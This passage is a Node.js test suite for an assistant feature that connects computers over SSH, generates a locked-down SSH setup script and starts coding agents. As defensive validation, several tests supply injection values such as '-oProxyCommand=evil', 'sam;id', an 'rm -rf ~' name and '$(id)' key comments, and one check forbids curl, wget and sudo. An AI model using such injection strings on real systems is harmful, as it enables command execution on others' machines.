import assert from "node:assert/strict";
import { test } from "node:test";
import { chmod, mkdir, mkdtemp, readFile, readdir, realpath, rm, stat, writeFile } from "node:fs/promises";
import { execFile } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { setTimeout as pause } from "node:timers/promises";
import { promisify } from "node:util";
import { createAssistant } from "../assistant/create-assistant.mjs";
import { createWorker } from "../imessage/worker.mjs";
import { createCodingAgents, doorFolder, doorLabel, setupScript } from "./coding-agents.mjs";
import { createCredentials } from "./credentials.mjs";
import { createFileTools } from "./local-files.mjs";
import { tailscalePlaces } from "./tailscale.mjs";
import { writeMessageAttachment } from "../imessage/write-message-attachment.mjs";
import { createAutonomy } from "../autonomy/create-autonomy.mjs";
import { settingsSchema } from "../autonomy/autonomy-state.mjs";
import { createSites } from "../cloud/sites.mjs";
import { memoryStore } from "./memory-store.mjs";
import { createTranscript } from "../history/create-transcript.mjs";

const zone = "America/Denver";
const owner = "+15551234567";
const evening = Date.parse("2026-12-01T02:30:00Z");
const minute = 60_000;
const hour = 60 * minute;
const macbook = { name: "macbook", address: "macbook.example.ts.net", user: "sam" };
const folder = "~/Projects/my-app";
const brief = "Fix the failing checkout test in this repository and report what you changed in three lines.";
const session = "0a1b2c3d-1111-4222-8333-444455556666";
const tokenValue = "claude-token-value-that-stays-in-memory-123456";
const everyTool = ["computer_setup_file", "computer_connect", "computer_list", "computer_remove", "agent_folder_allow", "agent_chat_access", "agent_chat_list", "agent_chat_read", "agent_chat_send", "agent_run_start", "agent_run_status", "agent_run_list", "agent_run_stop"];
const backgroundTools = ["computer_list", "agent_run_start", "agent_run_status", "agent_run_list"];
const codingSkillTools = everyTool.filter(name => name !== "computer_setup_file");
const assistantAddress = "100.64.0.7";
const sampleKey = `ssh-ed25519 ${"B".repeat(68)} made-up`;
const run = promisify(execFile);
const off = /switched off/;

const encoded = text => Buffer.from(text).toString("base64");
const decoded = text => Buffer.from(text ?? "", "base64").toString("utf8");
const pieces = script => Object.fromEntries([...script.matchAll(/aa_(\w+)=\$\(aa_value '([A-Za-z0-9+/=]*)'\)/g)].map(([, name, value]) => [name, decoded(value)]));
const written = (script, file) => decoded(new RegExp(`printf '%s' '([A-Za-z0-9+/=]*)' \\| \\$aa_decode > "\\$aa_dir/${file}"`).exec(script)?.[1]);
const runsAsked = script => decoded(/for aa_run in \$\(aa_value '([A-Za-z0-9+/=]*)'\)/.exec(script)[1]).split(" ");
const withoutLiterals = script => script.replace(/'[A-Za-z0-9+/=]*'/g, "''");
const kindOf = script => (script.includes('echo "AA started"') ? "start" : script.includes('echo "AA reached"') ? "probe" : script.includes('echo "AA stop stopped"') ? "stop" : "status");
const modeOf = async file => (await stat(file)).mode & 0o777;
const call = (name, args, id = name) => ({ tool_calls: [{ id, type: "function", function: { name, arguments: JSON.stringify(args) } }] });
const lastResult = seen => JSON.parse(seen.messages.findLast(message => message.role === "tool").content);
const agentTools = seen => seen.tools.filter(name => everyTool.includes(name));
const sshArguments = (data, { name, address, user, port = 22 }) => ["-i", join(data, "computers", `${name}.key`), "-o", "BatchMode=yes", "-o", "IdentitiesOnly=yes",
  "-o", "StrictHostKeyChecking=accept-new", "-o", `UserKnownHostsFile=${join(data, "computers", "known_hosts")}`, "-o", "ConnectTimeout=10", "-p", String(port), "-l", user, "--", address, "/bin/sh -s"];

function fleet() {
  const calls = [];
  const computers = new Map();
  const computer = key => computers.get(key) ?? computers.set(key, { reachable: true, accepts: true, agents: { codex: "codex-cli 1.2.3", claude: "2.0.0 (Claude Code)" }, runs: new Map() }).get(key);
  const answer = (target, script) => {
    const kind = kindOf(script);
    if (kind === "probe") return ["AA reached", ...Object.entries(target.agents).map(([name, version]) => `AA agent ${name} ${encoded(version)}`), "AA done", ""].join("\n");
    if (kind === "start") {
      const piece = pieces(script);
      if (target.folders && !target.folders.includes(piece.folder)) return "AA error no-folder\n";
      if (!target.agents[piece.agent]) return "AA error no-agent\n";
      if (target.forcesFull && piece.access !== "full") return "AA error limit-refused\n";
      target.runs.set(piece.run, { ...piece, brief: written(script, "brief"), wrapper: written(script, "wrapper"), state: "running" });
      return "AA started\n";
    }
    if (kind === "stop") {
      const held = target.runs.get(pieces(script).run);
      if (!held) return "AA stop gone\n";
      if (held.state !== "running") return "AA stop ended\n";
      held.state = "stopped";
      return "AA stop stopped\n";
    }
    const lines = [];
    for (const id of runsAsked(script)) {
      const held = target.runs.get(id);
      if (!held || held.state === "running") {
        lines.push(`AA run ${id} ${held ? "running" : "gone"} - -`);
        continue;
      }
      if (held.state === "stopped") {
        lines.push(`AA run ${id} dead - -`);
        continue;
      }
      const output = held.output ?? "";
      lines.push(`AA run ${id} ended ${held.code} ${held.seconds}`, `AA last ${id} ${encoded(held.last ?? "")}`, `AA head ${id} ${encoded(output)}`, `AA tail ${id} ${encoded(output.slice(-6000))}`,
        `AA errors ${id} ${encoded(held.errors ?? "")}`);
    }
    return [...lines, "AA done", ""].join("\n");
  };
  const handle = via => async (file, args, { input = "", env } = {}) => {
    calls.push({ via, file, args: [...args], input, env });
    if (file === "/usr/bin/ssh-keygen") {
      if (args.includes("-t")) {
        const key = args[args.indexOf("-f") + 1];
        await writeFile(key, "a stand-in private key\n", { mode: 0o644 });
        await writeFile(`${key}.pub`, `ssh-ed25519 ${"A".repeat(68)} ${args[args.indexOf("-C") + 1]}\n`);
      }
      return { code: 0, stdout: "", stderr: "" };
    }
    const local = file === "/bin/sh";
    const target = computer(local ? "local" : args[args.indexOf("--") + 1]);
    if (!local && !target.reachable) return { code: 255, stdout: "", stderr: "ssh: connect to host port 22: Operation timed out" };
    if (!local && !target.accepts) return { code: 255, stdout: "", stderr: "Permission denied (publickey)." };
    return { code: 0, stdout: answer(target, input), stderr: "" };
  };
  return { calls, computer, execute: handle("execute"), start: handle("start"),
    scripts: kind => calls.filter(item => item.file !== "/usr/bin/ssh-keygen" && kindOf(item.input) === kind),
    end(key, id, { code = 0, seconds = 720, last = "", output = "", errors = "" }) {
      Object.assign(computer(key).runs.get(id), { state: "ended", code, seconds, last, output, errors });
    } };
}

async function bench(t, { enabled = true } = {}) {
  const base = await realpath(await mkdtemp(join(tmpdir(), "aa-coding-agents-")));
  t.after(() => rm(base, { recursive: true, force: true }));
  const data = join(base, "data");
  const home = join(base, "home");
  await mkdir(home);
  const machines = fleet();
  const time = { now: evening };
  const credentials = createCredentials({ dataDir: data });
  await credentials.ready();
  const network = { address: assistantAddress };
  const agents = createCodingAgents({ dataDir: data, home, credentials, enabled, now: () => time.now, execute: machines.execute, start: machines.start,
    env: { USER: "sam", SHELL: "/bin/zsh", OPENROUTER_API_KEY: "the-assistants-own-model-key" }, tailscale: { address: async () => network.address } });
  const state = {};
  const asked = [];
  const answers = { ask: true };
  const tools = kind => Object.fromEntries(agents.tools({ state, run: kind, ask: async what => { asked.push(what); return answers.ask; } }).map(tool => [tool.name, tool]));
  const use = (name, args, kind = "conversation") => {
    const tool = tools(kind)[name];
    return tool.run(tool.schema.parse(args));
  };
  const connect = async (machine = macbook) => assert.equal((await use("computer_connect", machine)).connected, true);
  const allow = async (computer, access, where = folder) => assert.equal((await use("agent_folder_allow", { computer, folder: where, access })).allowed, true);
  const records = async () => JSON.parse(await readFile(join(data, "agent-runs.json"), "utf8")).runs;
  return { base, data, home, machines, time, credentials, agents, state, asked, answers, tools, use, connect, allow, records, network };
}

function fakeVault() {
  const notes = new Map();
  return { notes, reads: [], has: () => true,
    async call(name, args) {
      const found = notes.get(args.path);
      if (name === "memory_get") return found ? { ok: true, note: { path: args.path + ".md", ...found } } : { ok: false, error: "note not found" };
      if (name !== "memory_put") throw new Error("unexpected tool " + name);
      if (found && args.baseRevision !== undefined && args.baseRevision !== found.revision) return { ok: false, conflict: true };
      const revision = (found?.revision ?? 0) + 1;
      notes.set(args.path, { content: args.content, revision });
      return { ok: true, note: { path: args.path + ".md", revision } };
    } };
}

async function household(t, { replies = [], enabled = true, withAutonomy = false } = {}) {
  const base = await realpath(await mkdtemp(join(tmpdir(), "aa-coding-agents-home-")));
  t.after(() => rm(base, { recursive: true, force: true }));
  const data = join(base, "data");
  const home = join(base, "home");
  await mkdir(home);
  const machines = fleet();
  const time = { now: evening };
  const credentials = createCredentials({ dataDir: data });
  await credentials.ready();
  const makeAgents = () => createCodingAgents({ dataDir: data, home, env: { USER: "sam" }, credentials, enabled, now: () => time.now, execute: machines.execute, start: machines.start,
    tailscale: { address: async () => assistantAddress } });
  const agents = makeAgents();
  const judged = [];
  const judge = async (kind, context) => {
    if (kind !== "go_ahead") return { fact: "fact", midturn: "add", announcement: "answer" }[kind] ?? null;
    judged.push(context);
    const [said, change] = context.split("\n\nThe change his assistant wants to make:\n");
    return (/with edit access/i.test(said) && /^Let Codex and Claude Code work in the folder /.test(change)) || (/so you can reach it/i.test(said) && /^Make a setup file for the computer /.test(change)) ? "go" : "ask_first";
  };
  const mcp = fakeVault();
  const store = memoryStore(mcp, { vault: "Private", path: "ea/state", owner, zone });
  await store.provision(5);
  const seen = [];
  const complete = async (messages, tools) => {
    seen.push({ messages: structuredClone(messages), tools: tools.map(item => item.function.name) });
    return replies.shift();
  };
  const autonomy = withAutonomy ? createAutonomy({ mcp, vault: "Private", zone, playbooks: {}, now: () => time.now, dataDir: data, judge }) : undefined;
  await autonomy?.start();
  const assistant = createAssistant({ mcp, statePath: "ea/state", complete, now: () => time.now, autonomy, judge, zone, agents, credentials });
  const sent = [];
  const attached = [];
  const transcript = createTranscript({ dir: data, now: () => time.now });
  const makeWorker = (currentAgents, overrides) => createWorker({
    store, assistant, now: () => time.now, zone, autonomy, agents: currentAgents, acknowledgeAfterMs: 60_000, transcript, judge,
    send: async (text, attachment) => {
      sent.push(text);
      if (attachment) attached.push(attachment);
    }, ...overrides,
  });
  const worker = makeWorker(agents);
  const restart = overrides => makeWorker(makeAgents(), overrides);
  const settings = async () => (await store.load()).state.autonomy?.settings ?? {};
  const records = async () => JSON.parse(await readFile(join(data, "agent-runs.json"), "utf8")).runs;
  const apart = {};
  const direct = (name, args, kind = "goal") => {
    const tool = agents.tools({ state: apart, run: kind, ask: async () => true }).find(item => item.name === name);
    return tool.run(tool.schema.parse(args));
  };
  return { base, data, machines, time, credentials, autonomy, judged, store, worker, seen, sent, attached, transcript, replies, settings, records, direct, assistant, restart };
}

const loadSkill = id => call("load_skill", { skill: "coding-agents" }, id);

test("the feature is off unless it is switched on: every tool refuses in plain words, nothing is run, and the assistant is offered none of them", async t => {
  const { agents, machines, use, data } = await bench(t, { enabled: false });
  assert.equal(agents.enabled, false);
  assert.equal(createCodingAgents({ dataDir: data }).enabled, false, "leaving the switch out leaves it off");
  const samples = { computer_setup_file: { name: "macbook", system: "mac" }, computer_connect: macbook, computer_list: {}, computer_remove: { name: "macbook" }, agent_folder_allow: { computer: "this-mac", folder, access: "read" },
    agent_chat_access: { computer: "macbook", agent: "codex", access: "read" },
    agent_chat_list: { computer: "macbook", agent: "codex" },
    agent_chat_read: { computer: "macbook", agent: "codex", ref: "example" },
    agent_chat_send: { computer: "macbook", agent: "codex", ref: "example", message: "Hello" },
    agent_run_start: { agent: "codex", folder, brief }, agent_run_status: { run: "abcdefghij" }, agent_run_list: {}, agent_run_stop: { run: "abcdefghij" } };
  assert.deepEqual(Object.keys(samples), everyTool);
  for (const [name, args] of Object.entries(samples)) assert.match((await use(name, args)).error, off, name);
  await agents.check();
  assert.deepEqual(await agents.finished(), []);
  assert.deepEqual(machines.calls, [], "no program was started");
  await assert.rejects(stat(data), "nothing was written");

  const home = await household(t, { enabled: false, replies: [loadSkill("k1"), { content: "That is switched off on this Mac." }] });
  await home.worker.receive(6, "Have Codex fix the failing test in my-app.");
  assert.deepEqual(agentTools(home.seen[1]), [], "with the skill loaded and the switch off, no agent tool is offered");
  assert.ok(home.seen[1].tools.includes("credential_list"), "the skill still loads with the tools that exist");
  await home.worker.tick();
  assert.deepEqual(home.machines.calls, []);
});

test("connecting a computer asks first, makes one private key pair, names both ways in when the login fails and the agents found when it works", async t => {
  const { data, machines, asked, answers, use, time } = await bench(t);
  answers.ask = false;
  assert.deepEqual(await use("computer_connect", macbook), { error: "Alex's own texts do not say that." });
  assert.deepEqual(asked, ["Connect the computer macbook at macbook.example.ts.net, logging in as sam, so Codex and Claude Code can be run on it"]);
  assert.deepEqual(machines.calls, [], "nothing ran and no key was made before Alex asked");

  answers.ask = true;
  machines.computer(macbook.address).accepts = false;
  const refused = await use("computer_connect", macbook);
  const key = join(data, "computers", "macbook.key");
  const line = (await readFile(`${key}.pub`, "utf8")).trim();
  assert.deepEqual(Object.keys(refused), ["connected", "why", "publicKey", "steps", "note"]);
  assert.equal(refused.connected, false);
  assert.equal(refused.publicKey, line);
  assert.match(refused.why, /did not accept the key/);
  assert.equal(refused.steps.length, 2, "one step for each way in");
  assert.match(refused.steps[0], /^The setup file, which is the recommended way in: make it with computer_setup_file .* no admin password.* only over Tailscale.* port 2222 unless another was chosen\.$/);
  assert.match(refused.steps[1], /own remote login: on a Mac, switch on Remote Login under System Settings, General, Sharing; on Linux, install and start the SSH server\. It listens on every network/);
  assert.match(refused.steps[1], /one line, to the file ~\/\.ssh\/authorized_keys .* user sam\.$/);
  assert.match(refused.note, /two ways in, and one is enough/);
  machines.computer(macbook.address).reachable = false;
  machines.computer(macbook.address).accepts = true;
  assert.match((await use("computer_connect", macbook)).why, /did not answer/);
  machines.computer(macbook.address).reachable = true;
  machines.computer(macbook.address).accepts = false;
  assert.deepEqual(machines.calls[0], { via: "execute", file: "/usr/bin/ssh-keygen", args: ["-q", "-t", "ed25519", "-N", "", "-C", "aa-personal-assistant-macbook", "-f", key], input: "",
    env: machines.calls[0].env });
  assert.equal(await modeOf(join(data, "computers")), 0o700);
  assert.equal(await modeOf(key), 0o600, "the private key is readable by its owner alone, whatever the key program left");
  assert.match(await readFile(key, "utf8"), /stand-in private key/);
  await assert.rejects(stat(join(data, "computers", "computers.json")), "a computer that refused the login is not recorded");

  machines.computer(macbook.address).accepts = true;
  time.now += minute;
  assert.deepEqual(await use("computer_connect", macbook), { connected: true, computer: "macbook", address: macbook.address, user: "sam", agents: { codex: "codex-cli 1.2.3", claude: "2.0.0 (Claude Code)" } });
  assert.equal(machines.calls.filter(item => item.file === "/usr/bin/ssh-keygen").length, 1, "the key pair made the first time is used again");
  assert.equal(await modeOf(join(data, "computers", "computers.json")), 0o600);

  machines.computer("studio.local").agents = {};
  const bare = await use("computer_connect", { name: "studio-mini", address: "studio.local", user: "sam", port: 2222 });
  assert.deepEqual(bare.agents, {});
  assert.match(bare.note, /Neither Codex nor Claude Code was found/);
  assert.deepEqual(machines.calls.at(-1).args, sshArguments(data, { name: "studio-mini", address: "studio.local", user: "sam", port: 2222 }));

  const listed = await use("computer_list", {});
  assert.deepEqual(listed.computers.map(item => [item.name, item.address, item.user, item.agents.codex]), [["this-mac", "this Mac", "sam", "codex-cli 1.2.3"],
    ["macbook", "macbook.example.ts.net", "sam", "codex-cli 1.2.3"], ["studio-mini", "studio.local:2222", "sam", "not found"]]);
  assert.equal(listed.computers[1].lastReached, new Date(time.now).toISOString());
  assert.doesNotMatch(JSON.stringify(listed), /ssh-ed25519|\.key|private/, "a list never carries a key or where one is kept");
  assert.match((await use("computer_connect", { ...macbook, name: "this-mac" })).error, /always there/);
  for (const bad of [{ ...macbook, address: "-oProxyCommand=evil" }, { ...macbook, address: "host name" }, { ...macbook, user: "sam;id" }, { ...macbook, name: "My Mac" }]) {
    assert.throws(() => use("computer_connect", bad), "an address, user or name that is not a plain one is refused before anything runs");
  }
});

test("removing a computer deletes its key pair, forgets its folders and says the line on that computer is the owner's to remove", async t => {
  const { data, machines, state, use, connect, allow } = await bench(t);
  await connect();
  await allow("macbook", "edit");
  await allow("this-mac", "read");
  await writeFile(join(data, "computers", "known_hosts"), "macbook.example.ts.net ssh-ed25519 AAAA\n");
  const started = await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief });
  assert.match((await use("computer_remove", { name: "macbook" })).error, /still going/);
  await use("agent_run_stop", { run: started.run });
  const removed = await use("computer_remove", { name: "macbook" });
  assert.deepEqual([removed.removed, removed.keyPairDeleted], ["macbook", true]);
  assert.match(removed.note, /What was set up on that computer is Alex's to remove.* with the word remove after it .* deletes the line for this key from ~\/\.ssh\/authorized_keys/);
  assert.deepEqual((await readdir(join(data, "computers"))).sort(), ["computers.json", "known_hosts"]);
  assert.deepEqual(machines.calls.at(-1).args, ["-R", "macbook.example.ts.net", "-f", join(data, "computers", "known_hosts")]);
  assert.deepEqual(state.autonomy.settings.agentFolders, [{ computer: "this-mac", folder, access: "read" }], "what was allowed on that computer is forgotten with it");
  assert.deepEqual((await use("computer_list", {})).computers.map(item => item.name), ["this-mac"]);
  assert.match((await use("computer_remove", { name: "macbook" })).error, /No computer is connected under that name/);
  assert.match((await use("computer_remove", { name: "this-mac" })).error, /cannot be removed/);
  assert.match((await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief })).error, /No computer is connected/);
});

test("a setup file is made only when the owner asked: it makes that computer's key pair, saves one private script named for the computer, and returns the sentences to pass on", async t => {
  const { data, machines, asked, answers, use, tools, network } = await bench(t);
  const folderOfFiles = join(data, "computers");
  answers.ask = false;
  assert.deepEqual(await use("computer_setup_file", { name: "macbook", system: "mac" }), { error: "Alex's own texts do not say that." });
  assert.deepEqual(asked, ["Make a setup file for the computer macbook, a Mac, that lets this Mac log in to it over Tailscale on port 2222"]);
  assert.deepEqual(machines.calls, [], "no key was made before Alex asked");
  await assert.rejects(stat(folderOfFiles), "and nothing was written");

  answers.ask = true;
  const made = await use("computer_setup_file", { name: "macbook", system: "mac" });
  const file = join(folderOfFiles, "connect-macbook.command");
  assert.deepEqual(Object.keys(made), ["made", "computer", "system", "port", "file", "does", "acceptsOnlyFrom", "say", "undo", "note"]);
  assert.deepEqual([made.made, made.computer, made.system, made.port, made.file, made.acceptsOnlyFrom], [true, "macbook", "mac", 2222, file, assistantAddress]);
  assert.match(made.does, /^Run once on macbook, it opens a private SSH door .* port 2222, .* no admin password\.$/);
  assert.equal(made.say.length, 4);
  assert.match(made.say[1], /^On macbook, open Terminal and run: sh ~\/Downloads\/connect-macbook\.command$/);
  assert.match(made.say[3], /Now text your assistant/);
  assert.equal(made.undo, "To undo it later, on macbook: sh ~/Downloads/connect-macbook.command remove");
  assert.match(made.note, /accepted only from this Mac's Tailscale address, 100\.64\.0\.7\. Send the file now with computer_setup_file_send/);
  assert.equal(await modeOf(file), 0o700);
  assert.equal(machines.calls.length, 1, "the one program run was the key maker");
  assert.equal(machines.calls[0].args.at(-1), join(folderOfFiles, "macbook.key"), "the key is the one computer_connect uses");
  const publicLine = (await readFile(join(folderOfFiles, "macbook.key.pub"), "utf8")).trim();
  const script = await readFile(file, "utf8");
  assert.equal(script, setupScript({ name: "macbook", port: 2222, publicKey: publicLine, from: assistantAddress }), "the saved file is the script built from the four checked values and nothing else");
  assert.ok(script.includes(`aa_key='${publicLine.split(" ").slice(0, 2).join(" ")}'`), "the public half of the key is in the file");
  assert.doesNotMatch(script, /stand-in private key|PRIVATE KEY/, "the private half is not");
  assert.doesNotMatch(JSON.stringify(made), /ssh-ed25519|\.key\b|PRIVATE KEY/, "the result carries no key and does not say where one is kept");

  network.address = null;
  const forLinux = await use("computer_setup_file", { name: "macbook", system: "linux", port: 2300 });
  assert.equal(forLinux.file, join(folderOfFiles, "connect-macbook.sh"));
  assert.equal(forLinux.acceptsOnlyFrom, "any address");
  assert.match(forLinux.note, /could not be read, so the key line in the file has no from restriction/);
  assert.match(forLinux.say[1], /^On macbook, open a terminal and run: sh ~\/Downloads\/connect-macbook\.sh$/);
  const second = await readFile(forLinux.file, "utf8");
  assert.ok(second.includes("aa_from=''") && second.includes("aa_port='2300'"));
  assert.deepEqual((await readdir(folderOfFiles)).sort(), ["connect-macbook.sh", "macbook.key", "macbook.key.pub"], "one setup file is kept for a computer, and the key pair made the first time is used again");
  assert.equal(machines.calls.length, 1);

  assert.match((await use("computer_setup_file", { name: "this-mac", system: "mac" })).error, /needs no setup file/);
  for (const bad of [{ name: "My Mac", system: "mac" }, { name: "macbook", system: "windows" }, { name: "macbook", system: "mac", port: 80 }, { name: "macbook", system: "mac", port: 65536 },
    { name: "macbook", system: "mac", port: 2222.5 }, { name: "macbook'; id; '", system: "mac" }, { name: "macbook", system: "mac", address: "100.64.0.9" }]) {
    assert.throws(() => use("computer_setup_file", bad), "a name, system or port that is not a plain one is refused before anything runs");
  }
  assert.ok(!Object.hasOwn(tools("goal"), "computer_setup_file"), "background work cannot make one");
  await use("computer_remove", { name: "macbook" });
  assert.deepEqual(await readdir(folderOfFiles), ["computers.json"], "removing the computer deletes its setup file with its key pair");
});

test("the setup script is one fixed text whose only variable parts are the name, the port, the public key and the assistant's address, and each is refused unless it matches its strict pattern", { skip: process.platform === "win32" }, async t => {
  const given = { name: "macbook", port: 2222, publicKey: sampleKey, from: assistantAddress };
  const script = setupScript(given);
  const lines = script.split("\n");
  assert.equal(lines[0], "#!/bin/sh");
  const other = setupScript({ name: "studio-mini", port: 40022, publicKey: `ssh-ed25519 ${"C".repeat(70)}`, from: "" }).split("\n");
  const differing = lines.flatMap((line, index) => (line === other[index] ? [] : [line]));
  assert.deepEqual(differing, ["aa_name='macbook'", "aa_port='2222'", `aa_key='ssh-ed25519 ${"B".repeat(68)}'`, "aa_note='aa-personal-assistant-macbook'", `aa_from='${assistantAddress}'`]);
  assert.equal(lines.length, other.length);

  for (const name of ["My Mac", "macbook'; rm -rf ~; '", "mac book", "$(id)", "this-mac", "a".repeat(49), "", undefined, 7]) assert.equal(setupScript({ ...given, name }), null, `the name ${name}`);
  for (const port of [22, 80, 1023, 65536, 2222.5, "2222", "2222; id", null, NaN]) assert.equal(setupScript({ ...given, port }), null, `the port ${port}`);
  for (const publicKey of ["", undefined, `ssh-rsa ${"B".repeat(68)}`, `ssh-ed25519 ${"B".repeat(20)}`, `ssh-ed25519 ${"B".repeat(60)}';id;'`, `ssh-ed25519 ${"B".repeat(68)}\nssh-ed25519 ${"B".repeat(68)}`,
    `command="id" ssh-ed25519 ${"B".repeat(68)}`, `ssh-ed25519 ${"B".repeat(60)}$(id)`]) assert.equal(setupScript({ ...given, publicKey }), null, `the key ${publicKey}`);
  for (const from of ["10.0.0.1", "192.168.1.5", "100.63.255.255", "100.128.0.1", "100.64.0.256", "100.64.0.07", "100.64.0.7\" ssh-ed25519", "100.64.0.7'", "macbook.example.ts.net", "fd7a:115c:a1e0::1", 7, null]) {
    assert.equal(setupScript({ ...given, from }), null, `the address ${from}`);
  }
  const hostile = setupScript({ ...given, publicKey: `ssh-ed25519 ${"B".repeat(68)} $(touch~/owned)\`id\`"` });
  assert.equal(hostile, script, "a key's own comment never reaches the script: the comment is rebuilt from the checked name");

  const order = ['[ "$(id -u)" -ne 0 ] || aa_stop', 'if [ "${1:-}" = remove ]; then', `for aa_place in ${tailscalePlaces.join(" ")}; do`, '"$aa_tailscale" ip -4', "for aa_place in /usr/sbin/sshd /usr/bin/sshd /usr/local/sbin/sshd /opt/homebrew/sbin/sshd; do",
    'mkdir -p "$aa_door" && chmod 700 "$aa_door"', "ssh-keygen -q -t ed25519", 'aa_keep "$aa_door/sshd_config.new" "$aa_door/sshd_config" 600', 'mkdir "$aa_home/.ssh" && chmod 700 "$aa_home/.ssh"', ': > "$aa_keys" && chmod 600 "$aa_keys"',
    'if grep -q -x -F -e "$aa_line" "$aa_keys"; then', '"$aa_sshd" -t -f "$aa_door/sshd_config"', 'aa_told=$(/bin/sh "$aa_door/$aa_start" 2)', 'launchctl bootstrap "gui/$(id -u)" "$aa_plist"', "| crontab -; then",
    'aa_say "Tailscale address: $aa_address"', 'aa_say "Port: $aa_port"', 'aa_say "User: $aa_user"'];
  const places = order.map(piece => script.lastIndexOf(piece));
  assert.ok(places.every(place => place > 0), `a step is missing from the script: ${order[places.findIndex(place => place <= 0)]}`);
  assert.deepEqual(places, [...places].sort((a, b) => a - b), "the steps run in the order the owner is told");
  assert.ok(script.indexOf('[ "$(id -u)" -ne 0 ]') < script.search(/\b(?:mkdir|rm|mv|cat >|chmod)\b/), "it refuses to run as root before it writes or removes anything");
  assert.equal(lines.at(-2), 'aa_say "Now text your assistant: connect $aa_name at $aa_address, user $aa_user, port $aa_port"', "the last thing printed is the line to text back");
  for (const setting of ["printf 'Port %s\\n' \"$aa_port\"", "printf 'ListenAddress %s\\n' \"$aa_address\"", "printf 'HostKey \"%s\"\\n'", "printf 'PidFile \"%s\"\\n'", 'aa_keys_setting=".ssh/authorized_keys"', '"PubkeyAuthentication yes"',
    '"PasswordAuthentication no"', '"KbdInteractiveAuthentication no"', '"UsePAM no"', '"AllowUsers $aa_user"', '"PermitRootLogin no"', '"X11Forwarding no"', '"AllowTcpForwarding no"', '"AllowAgentForwarding no"', '"PermitTunnel no"']) {
    assert.ok(script.includes(setting), `the listener's settings lack ${setting}`);
  }
  assert.ok(script.includes('nohup "$aa_sshd" -D -f "$aa_config" -E "$aa_log" </dev/null >/dev/null 2>&1 &'), "the listener is started detached, as the owner's own user");
  assert.ok(script.includes('aa_line="from=\\"$aa_from\\" $aa_key $aa_note"') && script.includes('aa_line="$aa_key $aa_note"'), "the key line is limited to the assistant's address when that address is known");
  assert.ok(script.includes(`<key>Label</key><string>${doorLabel}</string>`) && script.includes("<string>/usr/bin/open</string><string>-a</string><string>Terminal</string><string>' \"$aa_start_xml\" '</string></array>"),
    "the login item opens Terminal on the start file, as the installer's own does");
  assert.ok(script.includes(`aa_door="$aa_home/${doorFolder}"`) && script.includes('aa_home="${AA_DOOR_HOME:-${HOME:-}}"') && script.includes('aa_no_login_item="${AA_DOOR_NO_LOGIN_ITEM:-}"'));
  assert.doesNotMatch(script.replace("http://www.apple.com/DTDs/PropertyList-1.0.dtd", "the property list type"), /\b(?:curl|wget|scp|rsync)\b|https?:|^\s*sudo\b|\bsudo -/m,
    "it reaches for nothing on the network and never asks for an admin password");
  assert.doesNotMatch(script.replace(/^(?:aa_name|aa_note)=.*$/gm, ""), /macbook|sam\b/, "nothing about one person's machines is in the text");

  const base = await realpath(await mkdtemp(join(tmpdir(), "aa-door-")));
  t.after(() => rm(base, { recursive: true, force: true }));
  const file = join(base, "connect-macbook.command");
  await writeFile(file, script, { mode: 0o700 });
  assert.equal((await run("/bin/sh", ["-n", file])).stderr, "", "the shell reads the whole script without a syntax error");
  const fakeHome = join(base, "home with a space");
  await mkdir(join(fakeHome, ".ssh"), { recursive: true });
  const others = `ssh-ed25519 ${"D".repeat(68)} someone-else\n`;
  await writeFile(join(fakeHome, ".ssh", "authorized_keys"), `${others}from="${assistantAddress}" ssh-ed25519 ${"B".repeat(68)} aa-personal-assistant-macbook\n`);
  const env = { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: join(base, "unused"), AA_DOOR_HOME: fakeHome, AA_DOOR_NO_LOGIN_ITEM: "1" };
  const wrong = await run("/bin/sh", [file, "uninstall"], { env }).catch(error => error);
  assert.equal(wrong.code, 1);
  if (process.getuid() === 0) return assert.match(wrong.stderr, /Stopped: Run this as yourself, without sudo and not as root\. Nothing was changed\./);
  assert.match(wrong.stderr, /Stopped: Run this file with nothing after its name to set up, or with the one word remove to undo it\. Nothing was changed\./);
  assert.deepEqual(await readdir(fakeHome), [".ssh"], "a word it does not know changes nothing");
  const removed = await run("/bin/sh", [file, "remove"], { env });
  assert.match(removed.stdout, /There was no door folder at .*aa-personal-assistant-door\.\n(?:There was no login item\.|Your crontab was left alone, as this run was told to\.)\nRemoved the assistant's line from .*authorized_keys\.\nDone\./);
  assert.equal(await readFile(join(fakeHome, ".ssh", "authorized_keys"), "utf8"), others, "remove takes out the assistant's line and leaves every other key");
  await assert.rejects(stat(join(base, "unused")), "the stand-in home is the only folder it worked in");
});

test("the assistant sends the setup file to the owner as an attachment with its caption, through the same path as a document, and only a file it made", async t => {
  const caption = "I've attached connect-macbook.command. Save it on your MacBook, then in Terminal run: sh ~/Downloads/connect-macbook.command. Text me the last line it prints.";
  const home = await household(t, { replies: [
    call("load_skill", { skill: "ssh-connection" }, "k1"),
    call("computer_setup_file_send", { name: "macbook", caption }, "x1"),
    call("computer_setup_file", { name: "macbook", system: "mac" }, "m1"),
    call("computer_setup_file_send", { name: "macbook", caption }, "x2"),
  ] });
  const { data, worker, seen, sent, attached, transcript } = home;
  await worker.receive(6, "Set up my MacBook so you can reach it.");
  assert.ok(!seen[0].tools.includes("computer_setup_file") && !seen[0].tools.includes("computer_setup_file_send"), "neither tool is offered until the skill that names the setup file is in use");
  assert.ok(["computer_setup_file", "computer_connect", "computer_list", "computer_remove", "computer_setup_file_send"].every(name => seen[1].tools.includes(name)), "the skill brings the setup file and the way to send it");
  assert.match(lastResult(seen[2]).error, /No setup file has been made for that computer/, "a file that was never made cannot be sent");
  const made = lastResult(seen[3]);
  const file = join(data, "computers", "connect-macbook.command");
  assert.equal(made.file, file);
  assert.equal(seen.length, 4, "sending the file ends the reply");
  assert.deepEqual(attached, [{ title: "connect-macbook.command", format: "file", path: file, caption }]);
  assert.deepEqual(sent, ["ssh-connection loaded", caption]);
  const outbox = await realpath(await mkdtemp(join(tmpdir(), "aa-door-outbox-")));
  t.after(() => rm(outbox, { recursive: true, force: true }));
  const written = await writeMessageAttachment(outbox, attached[0]);
  assert.equal(written, join(outbox, "connect-macbook.command"), "the owner gets it under the name the sentences use");
  assert.equal(await readFile(written, "utf8"), await readFile(file, "utf8"));
  assert.equal(await modeOf(written), 0o700);
  assert.match(JSON.stringify(await transcript.view()), /Messages accepted the attachment “connect-macbook\.command”/);
